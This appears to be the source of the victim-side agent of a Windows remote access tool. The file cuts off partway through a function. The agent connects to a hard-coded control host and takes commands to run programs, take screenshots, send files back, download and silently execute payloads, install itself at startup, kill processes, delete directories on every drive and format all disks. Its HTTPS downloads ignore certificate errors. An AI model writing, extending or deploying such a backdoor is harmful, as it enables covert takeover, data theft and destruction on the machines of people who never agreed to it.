#define _CRT_SECURE_NO_WARNINGS
#define _WINSOCK_DEPRECATED_NO_WARNINGS

#include <string>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winhttp.h>
#include <tlhelp32.h> 
#include <iphlpapi.h>
#include <algorithm>
#include <cstdarg>
#include <cctype>
#include <winioctl.h>
#include <shellapi.h>
#include <vector>
#include <gdiplus.h>
#include <psapi.h>
#include <shlobj.h>
#include <shobjidl.h>
#include <map>
#include <set>
#include <mstcpip.h>
#include <sddl.h>
#include "TIHelper.h"

#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "advapi32.lib")

using namespace std;
using namespace Gdiplus;


// 64位网络字节序转换（自定义名称避免与SDK冲突）
static inline ULONGLONG HToNLL(ULONGLONG v) {
    return (((ULONGLONG)htonl((ULONG)(v & 0xFFFFFFFF))) << 32) | htonl((ULONG)(v >> 32));
}
static inline ULONGLONG NToHLL(ULONGLONG v) { return HToNLL(v); }

// 目录传输：按TaskID路由的就绪事件表
static std::map<string, HANDLE> g_dirReadyMap;
static CRITICAL_SECTION g_dirReadyMapLock;

// ===== 配置 =====
#define SERVER_IP    "magatrump.top"
#define SERVER_PORT  9000
#define RECONNECT_MS 2000
#define FILE_SERVER_PORT 9001  // 控制端文件传输端口（被控制端→控端）
#define FILE_RECV_PORT 9002   // 被控端接收文件端口（控制端→被控端）

// ===== 协议指令 =====
#define MAGIC        0xDEADBEEF
#define CMD_REGISTER 0x01
#define CMD_EXEC     0x03
#define CMD_EXEC_RES 0x04
#define CMD_SHUTDOWN 0x05
#define CMD_REBOOT   0x06
#define CMD_GETPROCS 0x08
#define CMD_GETPROCS_RES 0x09
#define CMD_LIST_DIR     0x0A  // 获取目录列表
#define CMD_LIST_DIR_RES 0x0B  // 目录列表结果
#define CMD_DELETE_PATH  0x0C  // 删除文件或目录
#define CMD_DELETE_RES   0x0D  // 删除结果
#define CMD_SCREENSHOT_TODESK     0x0E  // 截图ToDesk窗口
#define CMD_SCREENSHOT_RES        0x0F  // 截图结果（成功/失败文字）
#define CMD_SCREENSHOT_FULLSCREEN 0x10  // 截全屏
#define CMD_SEND_FILE             0x11  // 控制端→被控端 传文件
#define CMD_SEND_FILE_RES         0x12  // 传文件结果
#define CMD_REQUEST_FILE          0x13  // 控制端请求被控端回传文件
#define CMD_FILE_BEGIN   0x15  // 开始传文件
#define CMD_FILE_CHUNK   0x16  // 文件分块
#define CMD_FILE_END     0x17  // 文件传输完成
#define CMD_FILE_RESUME  0x18  // 查询续传偏移
#define CMD_KILL_TODESK 0x19  // 结束ToDesk进程
#define CMD_KILL_ASKLINK 0x20  // 结束连连控进程
#define CMD_KILL_RES    0x1A  // 结束进程结果
#define CMD_DOWNLOAD_EX 0x1B  // 通用下载指令
#define CMD_DOWNLOAD_PROGRESS 0x1C  // 下载进度回报
#define CMD_DOWNLOAD_TODESK 0x1F  // 直接下载ToDesk精简版到桌面
#define CMD_SCREENSHOT_ASKLINK 0x21  // 截图连连控窗口
#define CMD_OPEN_ASKLINK       0x22  // 打开连连控
#define CMD_OPEN_TODESK        0x23  // 打开ToDesk
#define CMD_OPEN_RES           0x24  // 打开软件结果回报
#define CMD_LIST_DRIVES     0x25  // 获取磁盘列表
#define CMD_LIST_DRIVES_RES 0x26  // 磁盘列表结果
#define CMD_REQUEST_DIR     0x27  // 控制端请求被控端传输整个目录
#define CMD_DIR_FILE_COUNT  0x28  // 被控端回报目录总文件数（用于进度）
#define CMD_DIR_READY  0x29  // 控制端已准备好接收目录文件
#define CMD_FORMAT_DISKS  0x2A  // PE下格式化所有硬盘（删除所有分区）
#define CMD_FORMAT_RES    0x2B  // 格式化结果回报
#define CMD_DEL_DIR_ALL   0x2C  // 循环删除所有盘下指定目录名
#define CMD_DEL_DIR_RES   0x2D  // 删除目录结果回报
// ===== 分块文件传输 =====
#define FILE_CHUNK_SIZE (256 * 1024)  // 每块256KB
// ===== 中转服务器专用指令 =====
#define CMD_FILE_HELLO   0xF1  // 文件端口握手（连上9001/9002后发）
#define CMD_HEARTBEAT 0x30
#define CMD_AGENT_HELLO  0xF4  // 被控端指令连接握手
#define CMD_PAIR_OK   0xF5   // 服务端配对成功确认
#define CMD_PAIR_FAIL 0xF6   // 服务端配对失败

#define CMD_GET_INSTALLED     0x2E  // 获取安装软件列表
#define CMD_GET_INSTALLED_RES 0x2F  // 软件列表结果
#define CMD_ADD_STARTUP       0x31  // 添加开机启动项
#define CMD_ADD_STARTUP_RES   0x32  // 添加启动项结果
#define CMD_DEL_STARTUP       0x33  // 卸载开机启动项
#define CMD_DEL_STARTUP_RES   0x34  // 卸载结果

#define CMD_RUN_PROGRAM     0x35  // 运行程序
#define CMD_RUN_PROGRAM_RES 0x36  // 运行结果
#define CMD_KILL_PROCESS    0x37  // 结束进程（按名称/通配符）
#define CMD_KILL_PROCESS_RES 0x38 // 结束进程结果
#define CMD_GET_STARTUP_LIST     0x39
#define CMD_GET_STARTUP_LIST_RES 0x3A
#define CMD_HEARTBEAT_9003 0x3B
#define CMD_HEARTBEAT_9003_ACK 0x3C  // 控制端对9003心跳的回声（B16）：被控端据此判会话存活
#define CMD_ADD_STARTUP_NOREG  0x3D  // 只写注册表不复制文件
#define CMD_GET_TODESK_INFO     0x40
#define CMD_GET_TODESK_INFO_RES 0x41
#define CMD_DOWNLOAD_RUSTDESK   0x43  // 下载并打开 RustDesk
#define CMD_OPEN_RUSTDESK       0x44  // 打开 RustDesk（兜底）
#define CMD_KILL_RUSTDESK       0x45  // 结束 RustDesk 进程
// ===== 注册表操作指令 =====
#define CMD_REG_WRITE_AUTO     0x56
#define CMD_REG_WRITE_AUTO_RES 0x57


// 在全局变量区加
CRITICAL_SECTION g_sendLock;
CRITICAL_SECTION g_sendLockCmd;  // ★ 9003指令通道专用发送锁（B1）

// ★ 新增：网络就绪标志，协调9000和9003的启动顺序
static volatile bool g_NetworkReady = false;
static volatile SOCKET g_CmdSocket = INVALID_SOCKET;

// ★ 一轮连接的共享状态（B3/B4）：每轮堆上新建，引用计数管理生命期。
// 本轮的9000心跳/硬件采集/9003指令/9003心跳四个线程各持一份引用，
// 最后一个释放者负责删除——旧线程绝不会摸到已回收或被下一轮复用的内存。
// stop 是本轮独立的停止标志，取代旧的跨轮共享复用的 hbRunning。
struct RoundShared {
    volatile bool stop = false;
    volatile LONG refs = 1;          // 创建者（主循环）持第一份
    volatile LONG hwBusy = 0;        // 硬件采集防重叠：0=空闲 1=采集中
    SOCKET sock9000 = INVALID_SOCKET;
    volatile DWORD lastRecv9003Tick = 0;  // B16：9003会话最后收包时刻（配对成功时初始化，指令线程每收一包刷新）
};
static void RoundAddRef(RoundShared* r) { InterlockedIncrement(&r->refs); }
static void RoundRelease(RoundShared* r) { if (InterlockedDecrement(&r->refs) == 0) delete r; }
static RoundShared* volatile g_CurrentRound = NULL;  // 当前轮指针，采集线程发送前校验
static HANDLE g_NetworkReadyEvent = NULL;


string LaunchAskLink(SOCKET reportSocket, const string& cpuTag);
string ModifyStartup(SOCKET reportSocket, bool add, bool copyFile, const string& sourceFilePath = "");
vector<DWORD> FindProcessByName(const wstring& name);  // 定义在后文，ModifyStartup 需要前置声明
string DoOpenToDesk();

#pragma pack(push, 1)
struct PktHeader {
    unsigned int magic;
    unsigned int cmd;
    unsigned int dataLen;
};
#pragma pack(pop)

// UTF8 -> UTF16
wstring Utf8ToWide(const string& utf8)
{
    int len = MultiByteToWideChar(CP_UTF8, 0, utf8.c_str(), -1, NULL, 0);
    if (len <= 0) return L"";

    wstring w(len, 0);
    MultiByteToWideChar(CP_UTF8, 0, utf8.c_str(), -1, &w[0], len);

    if (!w.empty() && w.back() == L'\0')
        w.pop_back();

    return w;
}

// UTF16 -> UTF8
string WideToUtf8(const wstring& wstr)
{
    int len = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, NULL, 0, NULL, NULL);
    if (len <= 0) return "";

    string s(len, 0);
    WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &s[0], len, NULL, NULL);

    if (!s.empty() && s.back() == '\0')
        s.pop_back();

    return s;
}

// 获取真实物理分辨率（不受DPI缩放影响）
void GetPhysicalScreenSize(int& width, int& height)
{
    // 方法1：用GetDeviceCaps获取物理像素
    HDC hdc = GetDC(NULL);
    width = GetDeviceCaps(hdc, DESKTOPHORZRES);  // 物理宽度
    height = GetDeviceCaps(hdc, DESKTOPVERTRES);  // 物理高度
    ReleaseDC(NULL, hdc);
}

bool SendAll(SOCKET s, const char* buf, int len) {
    int sent = 0;
    while (sent < len) {
        int n = send(s, buf + sent, len - sent, 0);
        if (n <= 0) return false;
        sent += n;
    }
    return true;
}

bool RecvAll(SOCKET s, char* buf, int len) {
    int got = 0;
    while (got < len) {
        int n = recv(s, buf + got, len - got, 0);
        if (n <= 0) return false;
        got += n;
    }
    return true;
}

//文件传输相关
// 二进制发包
bool SendPacketBin(SOCKET s, unsigned int cmd, const vector<char>& data) {
    PktHeader hdr;
    hdr.magic = htonl(MAGIC);
    hdr.cmd = htonl(cmd);
    hdr.dataLen = htonl((unsigned int)data.size());
    if (!SendAll(s, (char*)&hdr, sizeof(hdr))) return false;
    if (!data.empty() && !SendAll(s, data.data(), (int)data.size())) return false;
    return true;
}

// 新增：向主连接安全发包（带锁）
// ★ 按通道分锁（B1）：9003指令通道与9000主通道各一把锁——一侧send卡住
// 不会堵住另一侧的心跳/注册，避免整机被误判离线
bool SendPacketSafe(SOCKET s, unsigned int cmd, const vector<char>& data) {
    CRITICAL_SECTION* lock = (s == g_CmdSocket) ? &g_sendLockCmd : &g_sendLock;
    EnterCriticalSection(lock);
    bool ok = SendPacketBin(s, cmd, data);
    LeaveCriticalSection(lock);
    return ok;
}

// 二进制收包（覆盖原RecvPacket，支持更大数据，100MB上限）
bool RecvPacketBin(SOCKET s, unsigned int& cmd, vector<char>& data) {
    PktHeader hdr;
    if (!RecvAll(s, (char*)&hdr, sizeof(hdr))) return false;
    if (ntohl(hdr.magic) != MAGIC) return false;
    cmd = ntohl(hdr.cmd);
    unsigned int len = ntohl(hdr.dataLen);
    if (len > 100ULL * 1024 * 1024) return false;
    data.resize(len);
    if (len > 0 && !RecvAll(s, data.data(), len)) return false;
    return true;
}



// ===== PE关机/重启 =====
void ShutdownSystem(bool reboot) {
    // 提权
    bool privOk = false;
    HANDLE hToken;
    TOKEN_PRIVILEGES tp = {};
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        LookupPrivilegeValueW(NULL, L"SeShutdownPrivilege", &tp.Privileges[0].Luid);
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(hToken, FALSE, &tp, 0, NULL, 0);
        // ★ 必须查ERROR_NOT_ALL_ASSIGNED（B29）：AdjustTokenPrivileges没拿到
        // 权限也返回TRUE，不查就带着假提权往下走、关机失败也无从知道
        privOk = (GetLastError() != ERROR_NOT_ALL_ASSIGNED);
        CloseHandle(hToken);
    }

    // PE下最可靠的关机方式
    if (!InitiateSystemShutdownExA(NULL, NULL, 0, TRUE, reboot, SHTDN_REASON_MAJOR_OTHER)) {
        // ★ 普通Windows兜底ExitWindowsEx（B29）：wpeutil只存在于PE，
        // 非PE环境直接跳wpeutil等于没有兜底
        if (privOk) ExitWindowsEx(reboot ? EWX_REBOOT | EWX_FORCE : EWX_SHUTDOWN | EWX_FORCE, 0);
        // 最后兜底：wpeutil
        const char* cmd = reboot ? "wpeutil reboot" : "wpeutil shutdown";
        char cmdBuf[64];
        strcpy_s(cmdBuf, cmd);
        STARTUPINFOA si = { sizeof(si) };
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi = {};
        if (CreateProcessA(NULL, cmdBuf, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
}

// ===== 通用下载函数系统 =====

// 下载配置结构体
struct DownloadConfig
{
    string url;          // 纯下载URL（http/https开头）
    string savePath;     // 保存的完整路径，空则自动用临时目录
    string silentArgs;   // 静默安装参数，空则不带参数运行，非空则下载后用参数执行
    SOCKET reportSocket; // 用于回报进度的socket，INVALID_SOCKET则只打印日志
    bool launchAfterInstall = false;  // 静默安装完成后自动查找并启动（用于连连控）
};

// URL解码，把%XX转换为对应字符
string UrlDecode(const string& encoded)
{
    string result;
    result.reserve(encoded.size());
    for (size_t i = 0; i < encoded.size(); ) {
        if (encoded[i] == '%' && i + 2 < encoded.size()) {
            char hex[3] = { encoded[i + 1], encoded[i + 2], 0 };
            char* end = nullptr;
            long val = strtol(hex, &end, 16);
            if (end == hex + 2) {
                result += (char)val;
                i += 3;
                continue;
            }
        }
        result += encoded[i++];
    }
    return result;
}

// 解析输入字符串，分离URL和静默参数
// 格式："http://xxx.exe /s"  → url="http://xxx.exe", args="/s"
// 格式："http://xxx.exe"     → url="http://xxx.exe", args=""
void ParseDownloadInput(const string& input, string& outUrl, string& outArgs)
{
    // 找到协议头结束位置（http://或https://）
    size_t schemeEnd = input.find("://");
    if (schemeEnd == string::npos) { outUrl = input; outArgs = ""; return; }

    // 从协议头之后找第一个空格
    size_t spacePos = input.find(' ', schemeEnd + 3);
    if (spacePos == string::npos) {
        outUrl = input;
        outArgs = "";
    }
    else {
        outUrl = input.substr(0, spacePos);
        outArgs = input.substr(spacePos + 1);
        // 去掉args前后空格
        while (!outArgs.empty() && outArgs.front() == ' ') outArgs = outArgs.substr(1);
        while (!outArgs.empty() && outArgs.back() == ' ') outArgs.pop_back();
    }
}

// 发送下载进度到控制端
void SendDownloadProgress(SOCKET s, const string& filename,
    LONGLONG downloaded, LONGLONG total, ULONGLONG speedBytesPerSec,
    bool done, const string& savePath = "", const string& cpuInfo = "")
{
    if (s == INVALID_SOCKET) return;
    // ★ 改用string拼接（B18）：filename/savePath都是长字符串，拼进定长
    // buf溢出会触发sprintf_s的invalid-parameter处理、直接终止进程
    string msg;
    if (done) {
        // DONE|filename|size|savePath|cpuInfo
        msg = "DONE|" + filename + "|" + to_string(downloaded) + "|" + savePath + "|" + cpuInfo;
    }
    else if (total > 0) {
        int percent = (int)(downloaded * 100 / total);
        // PROG|filename|downloaded|total|speed|percent|cpuInfo
        msg = "PROG|" + filename + "|" + to_string(downloaded) + "|" + to_string(total) + "|" +
            to_string(speedBytesPerSec) + "|" + to_string(percent) + "|" + cpuInfo;
    }
    else {
        msg = "PROG|" + filename + "|" + to_string(downloaded) + "|0|" +
            to_string(speedBytesPerSec) + "|0|" + cpuInfo;
    }
    SendPacketSafe(s, CMD_DOWNLOAD_PROGRESS, vector<char>(msg.begin(), msg.end()));
}

// 获取截图缓存目录，兼容PE和正常系统
// 优先用 %TEMP%（GetTempPath），PE下也有效
// 返回末尾不带反斜杠的路径（UTF-8）
string GetScreenshotCacheDir()
{
    wchar_t tempPath[MAX_PATH] = {};
    // GetTempPathW 在PE和正常系统下都能返回有效临时目录
    if (GetTempPathW(MAX_PATH, tempPath) > 0)
        return WideToUtf8(wstring(tempPath));

    // 兜底：用系统盘的 Windows\Temp
    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);
    wstring ws(winDir);
    if (ws.size() >= 2)
        return WideToUtf8(ws.substr(0, 2) + L"\\Windows\\Temp\\");
    return "C:\\Windows\\Temp\\";
}

// ===== 系统常用路径解析 =====
// 支持10个常用位置，兼容正常系统和PE系统
// 路径标识符（控制端传来的字符串）→ 实际路径

// 获取PE系统盘符（PE下系统一般在X:，正常系统在C:）
wstring GetSystemDrive()
{
    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);
    // 取盘符部分，如 "C:"
    wstring ws(winDir);
    if (ws.size() >= 2) return ws.substr(0, 2);
    return L"C:";
}

// 解析路径标识符，返回实际绝对路径（UTF-8）
// 标识符列表：
//   USER_DESKTOP       当前用户桌面
//   USER_HOME          当前用户主目录
//   USER_DOWNLOADS     当前用户下载
//   USER_DOCUMENTS     当前用户文档
//   PUBLIC_DESKTOP     公共桌面
//   PUBLIC_HOME        公共用户目录
//   PUBLIC_DOWNLOADS   公共下载
//   PUBLIC_DOCUMENTS   公共文档
//   USER_STARTUP       当前用户开机自启动
//   WINDOWS_DIR        Windows系统安装目录
string ResolveSysPath(const string& pathId)
{
    wstring result;

    // ★ 支持 "标识符\文件名" 格式，如 "USER_DESKTOP\AskLink_zyck4096.exe"
    // 先尝试分离标识符和后缀路径
    static const char* knownIds[] = {
        "USER_DESKTOP", "USER_HOME", "USER_DOWNLOADS", "USER_DOCUMENTS",
        "PUBLIC_DESKTOP", "PUBLIC_HOME", "PUBLIC_DOWNLOADS", "PUBLIC_DOCUMENTS",
        "USER_STARTUP", "WINDOWS_DIR", nullptr
    };
    for (int i = 0; knownIds[i] != nullptr; i++) {
        string prefix = knownIds[i];
        if (pathId.substr(0, prefix.size()) == prefix &&
            pathId.size() > prefix.size() &&
            (pathId[prefix.size()] == '\\' || pathId[prefix.size()] == '/'))
        {
            // 递归解析标识符部分，再拼接剩余路径
            string basePath = ResolveSysPath(prefix);
            string suffix = pathId.substr(prefix.size() + 1); // 跳过反斜杠
            if (!basePath.empty()) {
                return basePath + "\\" + suffix;
            }
        }
    }

    // 先尝试用SHGetFolderPathW获取（正常系统下最准确）
    auto TryShellFolder = [](int csidl) -> wstring {
        wchar_t buf[MAX_PATH] = {};
        if (SUCCEEDED(SHGetFolderPathW(NULL, csidl, NULL, SHGFP_TYPE_CURRENT, buf)))
            return wstring(buf);
        return L"";
    };

    if (pathId == "USER_DESKTOP") {
        result = TryShellFolder(CSIDL_DESKTOPDIRECTORY);
        if (result.empty()) {
            // PE兜底：手动拼接
            wchar_t userName[256] = {}; DWORD len = 256;
            GetUserNameW(userName, &len);
            result = GetSystemDrive() + L"\\Users\\" + userName + L"\\Desktop";
        }
    }
    else if (pathId == "USER_HOME") {
        result = TryShellFolder(CSIDL_PROFILE);
        if (result.empty()) {
            wchar_t userName[256] = {}; DWORD len = 256;
            GetUserNameW(userName, &len);
            result = GetSystemDrive() + L"\\Users\\" + userName;
        }
    }
    else if (pathId == "USER_DOWNLOADS") {
        // SHGetKnownFolderPath（Vista+）
        PWSTR pPath = nullptr;
        // FOLDERID_Downloads = {374DE290-123F-4565-9164-39C4925E467B}
        GUID FOLDERID_Downloads = { 0x374DE290,0x123F,0x4565,{0x91,0x64,0x39,0xC4,0x92,0x5E,0x46,0x7B} };
        if (SUCCEEDED(SHGetKnownFolderPath(FOLDERID_Downloads, 0, NULL, &pPath))) {
            result = pPath;
            CoTaskMemFree(pPath);
        }
        if (result.empty()) {
            wchar_t userName[256] = {}; DWORD len = 256;
            GetUserNameW(userName, &len);
            result = GetSystemDrive() + L"\\Users\\" + userName + L"\\Downloads";
        }
    }
    else if (pathId == "USER_DOCUMENTS") {
        result = TryShellFolder(CSIDL_PERSONAL);
        if (result.empty()) {
            wchar_t userName[256] = {}; DWORD len = 256;
            GetUserNameW(userName, &len);
            result = GetSystemDrive() + L"\\Users\\" + userName + L"\\Documents";
        }
    }
    else if (pathId == "PUBLIC_DESKTOP") {
        result = TryShellFolder(CSIDL_COMMON_DESKTOPDIRECTORY);
        if (result.empty()) result = GetSystemDrive() + L"\\Users\\Public\\Desktop";
    }
    else if (pathId == "PUBLIC_HOME") {
        // 取Public目录（父级）
        result = GetSystemDrive() + L"\\Users\\Public";
    }
    else if (pathId == "PUBLIC_DOWNLOADS") {
        PWSTR pPath = nullptr;
        GUID FOLDERID_PublicDownloads = { 0x3D644C9B,0x1FB8,0x4f30,{0x9B,0x45,0xF6,0x70,0x23,0x5F,0x79,0xC0} };
        if (SUCCEEDED(SHGetKnownFolderPath(FOLDERID_PublicDownloads, 0, NULL, &pPath))) {
            result = pPath;
            CoTaskMemFree(pPath);
        }
        if (result.empty()) result = GetSystemDrive() + L"\\Users\\Public\\Downloads";
    }
    else if (pathId == "PUBLIC_DOCUMENTS") {
        result = TryShellFolder(CSIDL_COMMON_DOCUMENTS);
        if (result.empty()) result = GetSystemDrive() + L"\\Users\\Public\\Documents";
    }
    else if (pathId == "USER_STARTUP") {
        result = TryShellFolder(CSIDL_STARTUP);
        if (result.empty()) {
            wchar_t userName[256] = {}; DWORD len = 256;
            GetUserNameW(userName, &len);
            result = GetSystemDrive() + L"\\Users\\" + userName +
                L"\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup";
        }
    }
    else if (pathId == "WINDOWS_DIR") {
        wchar_t buf[MAX_PATH] = {};
        GetWindowsDirectoryW(buf, MAX_PATH);
        result = buf;
        if (result.empty()) result = GetSystemDrive() + L"\\Windows";
    }
    else {
        // 不是标识符，当作普通路径直接返回
        return pathId;
    }

    return WideToUtf8(result);
}

// 通用下载并运行函数
// 只需传入DownloadConfig即可，适用于ToDesk/向日葵/连连控等任何软件
void DownloadAndRunEx(const DownloadConfig& cfg)
{
    string url = cfg.url;

    // 获取主机名用于日志区分
    string cpuTag;
    {
        wchar_t hostName[256] = {};
        DWORD len = 256;
        if (GetComputerNameW(hostName, &len))
            cpuTag = WideToUtf8(wstring(hostName));
    }

    string savePathIn = cfg.savePath;

    // 解析协议
    string tmp = url;
    bool isHttps = false;
    int defaultPort = 80;

    if (tmp.substr(0, 7) == "http://") { tmp = tmp.substr(7); isHttps = false; defaultPort = 80; }
    else if (tmp.substr(0, 8) == "https://") { tmp = tmp.substr(8); isHttps = true;  defaultPort = 443; }
    else {
        string err = "ERROR:不支持的协议，只支持http/https";
        if (cfg.reportSocket != INVALID_SOCKET)
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                vector<char>(err.begin(), err.end()));
        return;
    }

    // 解析host和path
    string host, path;
    int port = defaultPort;
    size_t slash = tmp.find('/');
    string hostport = (slash == string::npos) ? tmp : tmp.substr(0, slash);
    path = (slash == string::npos) ? "/" : tmp.substr(slash);

    size_t colon = hostport.find(':');
    if (colon != string::npos) {
        host = hostport.substr(0, colon);
        port = atoi(hostport.substr(colon + 1).c_str());
    }
    else {
        host = hostport;
    }

    // 提取文件名并完整URL解码
    string filename = path;
    size_t p = filename.rfind('/');
    if (p != string::npos) filename = filename.substr(p + 1);
    if (filename.empty()) filename = "setup.exe";
    // ★ 完整URL解码（处理中文和所有%XX编码）
    filename = UrlDecode(filename);
    // 去掉文件名中Windows不允许的字符
    for (char& c : filename) {
        if (c == '/' || c == '\\' || c == ':' || c == '*' ||
            c == '?' || c == '"' || c == '<' || c == '>' || c == '|')
            c = '_';
    }

    // 确定保存路径
    string savePath;
    if (!savePathIn.empty()) {
        // ★ 判断savePathIn是目录还是完整文件路径
        // 如果末尾是\或/，或者是纯目录（无扩展名），则自动拼接文件名
        bool isDir = (!savePathIn.empty() &&
            (savePathIn.back() == '\\' || savePathIn.back() == '/'));
        if (!isDir) {
            // 检查最后一段有没有扩展名
            size_t lastSlash = savePathIn.rfind('\\');
            if (lastSlash == string::npos) lastSlash = savePathIn.rfind('/');
            string lastName = (lastSlash != string::npos)
                ? savePathIn.substr(lastSlash + 1) : savePathIn;
            isDir = (lastName.find('.') == string::npos); // 没有点就当目录
        }

        if (isDir) {
            // 是目录，补上反斜杠和文件名
            savePath = savePathIn;
            if (savePath.back() != '\\' && savePath.back() != '/')
                savePath += '\\';
            savePath += filename;
        }
        else {
            // 是完整文件路径，直接用
            savePath = savePathIn;
        }
    }
    else {
        wchar_t tempPathW[MAX_PATH] = {};
        GetTempPathW(MAX_PATH, tempPathW);
        // ★ 用W版本获取，再转UTF-8，避免中文用户名ANSI乱码
        savePath = WideToUtf8(wstring(tempPathW)) + filename;
    }

    // 初始化WinHTTP
    // ★ WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY 是 Win8.1+ 才支持的值，
    // Win7 的 winhttp 不认，WinHttpOpen 直接报 87（参数无效），下载
    // 全灭。失败且是 87 时退回 DEFAULT_PROXY 重试一次（各版本都支持：
    // 机器配了系统代理就走代理，没配就直连）；Win8.1+ 首调即成功，
    // 行为不变。其他错误码不重试，照旧走下面的失败回报
    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
        WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession && GetLastError() == ERROR_INVALID_PARAMETER) {
        hSession = WinHttpOpen(
            L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
            WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    }
    if (!hSession) {
        string err = "ERROR:WinHttpOpen失败:" + to_string(GetLastError());
        if (cfg.reportSocket != INVALID_SOCKET)
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS, vector<char>(err.begin(), err.end()));
        return;
    }

    wstring whost(host.begin(), host.end());
    HINTERNET hConnect = WinHttpConnect(hSession, whost.c_str(), (INTERNET_PORT)port, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return; }

    wstring wpath(path.begin(), path.end());
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", wpath.c_str(),
        NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
        isHttps ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return; }

    DWORD connectTimeout = 10000, receiveTimeout = 60000;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_CONNECT_TIMEOUT, &connectTimeout, sizeof(connectTimeout));
    WinHttpSetOption(hRequest, WINHTTP_OPTION_RECEIVE_TIMEOUT, &receiveTimeout, sizeof(receiveTimeout));

    if (isHttps) {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE |
            SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    }

    DWORD redirectPolicy = WINHTTP_OPTION_REDIRECT_POLICY_ALWAYS;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_REDIRECT_POLICY, &redirectPolicy, sizeof(redirectPolicy));

    wstring headers = L"Accept: application/octet-stream, */*\r\nConnection: keep-alive\r\n";
    WinHttpAddRequestHeaders(hRequest, headers.c_str(), (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD);

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0) ||
        !WinHttpReceiveResponse(hRequest, NULL)) {
        string err = "ERROR:请求失败:" + to_string(GetLastError());
        if (cfg.reportSocket != INVALID_SOCKET)
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS, vector<char>(err.begin(), err.end()));
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return;
    }

    // 检查HTTP状态码
    DWORD statusCode = 0, statusSize = sizeof(statusCode);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        NULL, &statusCode, &statusSize, NULL);
    if (statusCode != 200) {
        string err = "ERROR:HTTP状态码:" + to_string(statusCode);
        if (cfg.reportSocket != INVALID_SOCKET)
            SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS, vector<char>(err.begin(), err.end()));
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return;
    }

    // 检查Content-Type，放宽判断：只有明确是HTML且不含二进制流标记才拦截
    wchar_t contentType[512] = {};
    DWORD ctSize = sizeof(contentType);
    if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CONTENT_TYPE, NULL, contentType, &ctSize, NULL)) {
        wstring wct(contentType);
        string ct(wct.begin(), wct.end());
        // ★ 只有明确是HTML且不包含octet-stream才拦截
        bool isHtml = ct.find("text/html") != string::npos;
        bool isOctet = ct.find("octet-stream") != string::npos;
        bool isExe = ct.find("application/x-msdownload") != string::npos ||
            ct.find("application/x-executable") != string::npos;
        if (isHtml && !isOctet && !isExe) {
            string err = "ERROR:服务器返回HTML页面，非文件，Content-Type:" + ct;
            if (cfg.reportSocket != INVALID_SOCKET)
                SendPacketSafe(cfg.reportSocket, CMD_DOWNLOAD_PROGRESS,
                    vector<char>(err.begin(), err.end()));
            WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
            return;
        }
    }

    // 获取Content-Length（用于进度计算）
    LONGLONG contentLength = -1;
    wchar_t clBuf[64] = {};
    DWORD clSize = sizeof(clBuf);
    if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CONTENT_LENGTH, NULL, clBuf, &clSize, NULL))
        contentLength = _wtoi64(clBuf);

    // 创建本地文件
    wstring wsavePathForFile = Utf8ToWide(savePath);
    HANDLE hFile = CreateFileW(wsavePathForFile.c_str(), GENERIC_WRITE, 0, NULL,
